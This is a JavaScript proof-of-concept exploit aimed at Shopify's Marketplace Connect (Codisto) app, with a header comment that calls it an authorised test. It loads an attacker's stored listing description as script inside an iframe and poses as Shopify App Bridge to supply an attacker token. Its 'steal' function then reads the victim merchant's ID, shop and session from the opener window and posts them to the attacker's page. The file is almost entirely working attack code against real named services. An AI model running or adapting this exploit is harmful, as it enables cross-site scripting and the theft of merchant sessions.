/* Authorized security test, our own development stores only. Holds no secrets.
   #m=alert|run|start & h=mc-proxy (optional, other host of the same app) & k=ebay|amazon & a=ATTACKER_MERCHANT & p=PRODUCT & s=ATTACKER_SESSION & t=ATTACKER_TOKEN
   The only script source is the listing description saved on that product in the attacker's own store. */
var d0=document.getElementById('zq2219');
d0.innerHTML='<button id="zqgo" style="font-size:20px;padding:10px 24px">Open</button><pre id="zqlog" style="white-space:pre-wrap;word-break:break-all;font-size:14px;line-height:1.4"></pre>';
(function(){
  var p=new URLSearchParams(location.hash.slice(1)), m=p.get('m')||'run', L=document.getElementById('zqlog'), B=document.getElementById('zqgo');
  function log(x){L.textContent+=x+'\n';}
  /* The one click: this page opens again in a second window, this window goes to the visitor's own app. */
  if(m==='start'){ B.onclick=function(){ p.set('m','run'); window.open(location.pathname+'#'+p.toString(),'zqattack');
    location.href='https://admin.shopify.com/apps/shopify-marketplace-connect/home'; }; return; }
  B.remove();
  var O='https://'+(p.get('h')==='mc-proxy'?'mc-proxy.shopify.com':'shopui.codisto.com');
  /* Runs only if the saved description carries script. Reads the other window's app address. */
  function steal(){
    if(window.zqdone) return; window.zqdone=1;
    parent.postMessage({zq:1,text:'description script runs on '+document.domain+' in the attacker\'s frame, merchant '+Codisto.MerchantID},'*');
    var n=0,i=setInterval(function(){ n++; var o=parent.opener,k,w;
      try{ for(k=0;k<o.length;k++){ try{ w=o[k]; if(w.Codisto&&w.Codisto.MerchantID&&/session=/.test(w.location.search)){ clearInterval(i);
        var q=new URLSearchParams(w.location.search);
        parent.postMessage({zq:1,text:'read from the victim\'s window '+w.location.origin+w.location.pathname+'\n  merchant='+w.Codisto.MerchantID+'\n  shop='+q.get('shop')+'\n  session='+q.get('session')},'*');
        setTimeout(function(){alert(document.domain);},2500);
        return; } }catch(e){} } }catch(e){ }
      if(n>60){clearInterval(i);parent.postMessage({zq:1,text:'nothing found'},'*');} },500);
  }
  var u=O+'/'+p.get('a')+'/listings/product/'+(p.get('k')||'ebay')+'/'+p.get('p')+'?gridrequest=true&embedded=1&host='+btoa(location.host+'/admin').replace(/=+$/,'')+'&session='+p.get('s');
  var f=document.createElement('iframe'); f.style.cssText='width:100%;height:330px';
  f.name=m==='alert'?'if(!window.zqdone){window.zqdone=1;alert(document.domain)}':'('+steal+')()'; f.src=u;
  /* This page plays the Shopify admin for App Bridge and hands over the attacker's own token. */
  addEventListener('message',function(e){ if(e.origin!==O) return; var d=e.data||{}; if(d.zq){ log(d.text); return; }
    var a=d.payload||{}; if(a.type==='APP::SESSION_TOKEN::REQUEST')
      e.source.postMessage({type:'dispatch',payload:{type:'APP::SESSION_TOKEN::RESPOND',group:'SessionToken',payload:{sessionToken:p.get('t')}}},O); });
  d0.appendChild(f);
})();
